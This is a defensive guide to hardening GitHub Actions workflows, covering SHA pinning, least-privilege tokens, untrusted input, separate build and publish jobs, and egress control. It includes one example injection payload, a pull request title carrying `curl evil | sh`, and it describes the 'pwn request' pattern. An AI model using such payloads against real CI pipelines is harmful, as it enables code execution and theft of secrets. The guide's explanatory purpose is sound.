# Hardened GitHub Actions workflows

## Pin and resolve

A tag moves. A commit SHA does not. In March 2025 the release tags of a widely used action (tj-actions/changed-files) were moved to a commit that printed repository secrets into workflow logs, so every workflow that referenced a tag ran it. A research lab's token still publishes to a package index, so the same rule applies.

Resolve a pin from the release tag, and write the tag in a comment:

```bash
tag=$(gh api repos/<owner>/<repo>/releases/latest --jq .tag_name)
gh api repos/<owner>/<repo>/commits/"$tag" --jq .sha
```

Notes:

- For an action that lives in a subfolder (`r-lib/actions/setup-r`), the repository's commit is the pin: `r-lib/actions/setup-r@<sha>`. Where the project publishes a moving major tag (`v2`) instead of releases, resolve that tag (`commits/v2`) and say so in the comment.
- A tag that points to an annotated tag object returns the tag's SHA from `git/ref`; `commits/<tag>` returns the commit, which is what a workflow needs.
- Do not use a version from the last few days: newer than a week gets the same cooldown as a dependency (`dependency-security.md`).
- Dependabot and Renovate can update SHA pins and keep the comment in step. Give the bot only `contents: write` and `pull-requests: write` where it needs them, and review its pull requests like any other.
- Local actions (`uses: ./.github/actions/x`) are in your repository and need no pin; they still run with the job's token.

## Permissions

```yaml
permissions: {}          # top of the file: nothing by default

jobs:
  test:
    permissions:
      contents: read     # this job reads the repository, nothing else
```

- `write-all` and a missing `permissions:` key both hand every step a broad token. Set the repository default to read-only as well (Settings, Actions, General), and switch off "Allow GitHub Actions to create and approve pull requests" unless a workflow needs it.
- Grant a scope in the one job that uses it: `id-token: write` only in a publish job, `pull-requests: write` only in the job that comments.

## Untrusted input

- **Triggers.** `pull_request_target` and `workflow_run` run with the base repository's secrets and a write token. Do not check out, build or run the pull request's code under them (the "pwn request" pattern). Use `pull_request`: a pull request from a fork gets no secrets and a read-only token. Keep `pull_request_target` for jobs that never touch pull request code, such as adding a label.
- **Expressions.** `${{ ... }}` is pasted into the shell script before the shell sees it. A pull request title like `"; curl evil | sh; "` becomes code. Pass the value through an environment variable and use the variable:

```yaml
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "$TITLE"
```

Untrusted values include issue and pull request titles and bodies, comment and review bodies, branch names (`github.head_ref`, `pull_request.head.ref`), commit messages and author names, and the names of files and pages. The workflow audit flags these inside `run:` blocks.

- **Artifacts and caches** produced by a pull request are untrusted input to the next job. Do not run a binary or a script that a fork's job uploaded.

## Build, then publish

The job that installs and builds runs code from your dependencies and your repository. The job that publishes holds the credential. Keep them apart. `assets/release-pypi.yml` is the complete pinned example; its shape:

1. Trigger on a version tag only.
2. `permissions: {}` at the top.
3. Build job: `contents: read`, checkout with `persist-credentials: false`, locked install, tests, `uv build`, upload `dist/`.
4. Publish job: `needs: build`, `environment: pypi`, `id-token: write`, no checkout, downloads `dist/`, publishes with the trusted publisher action.

Before the first run add a trusted publisher on the package index (owner, repository, workflow file name, environment name) and delete any long-lived token secret. The environment gates nothing until it has required reviewers.

Install hygiene inside the build job:

- Python: `uv sync --locked`. To refuse source builds, which run `setup.py` or a build backend, add `--no-build` (uv) or `PIP_ONLY_BINARY=:all:` (pip). The environment variable matters for `python -m build`, which installs the project's build requirements in a fresh environment with its own pip run, so an option on your own `pip install` line does not reach it.
- npm: `npm ci --ignore-scripts`, run the project's build, then `npm pack`, upload the tarball, and publish that tarball from the publish job with `npm publish ./<tarball> --ignore-scripts`. Do not run `npm publish` on a checkout in the job that holds the credential: lifecycle scripts such as `prepublishOnly` would run there. Trusted publishing for npm needs a recent npm CLI and Node; check the registry's documentation for the versions.
- Never run `pull_request` code in the publish job.

## Egress control

`step-security/harden-runner` as the first step of a job records the hosts the job contacts (`egress-policy: audit`). After a clean run, move to `egress-policy: block` with the observed endpoints under `allowed-endpoints`. A blocked list protects against an exfiltration step added later, but only to the extent the allowed hosts are not shared by many tenants; see `agent-jobs-in-ci.md`.

## Automated check

```bash
python3 -I scripts/workflow_audit.py .github/workflows
zizmor --pedantic .github/workflows/      # if installed
```

`zizmor` flagged `write-all` permissions only with `--pedantic` in the version the source plugin tested, so use that flag. Neither tool sees repository settings.

## Red flags: stop before tagging

- a `uses:` reference that is not 40 hexadecimal characters;
- `id-token: write` or a registry secret in a job that installs or tests;
- `allow-unsafe-pr-checkout: true`;
- "ship now, harden next week": the release run is the exposure.

## Reporting

One finding per line: file and line, the rule, the exact fix. Say which controls live in repository settings and were not checked.
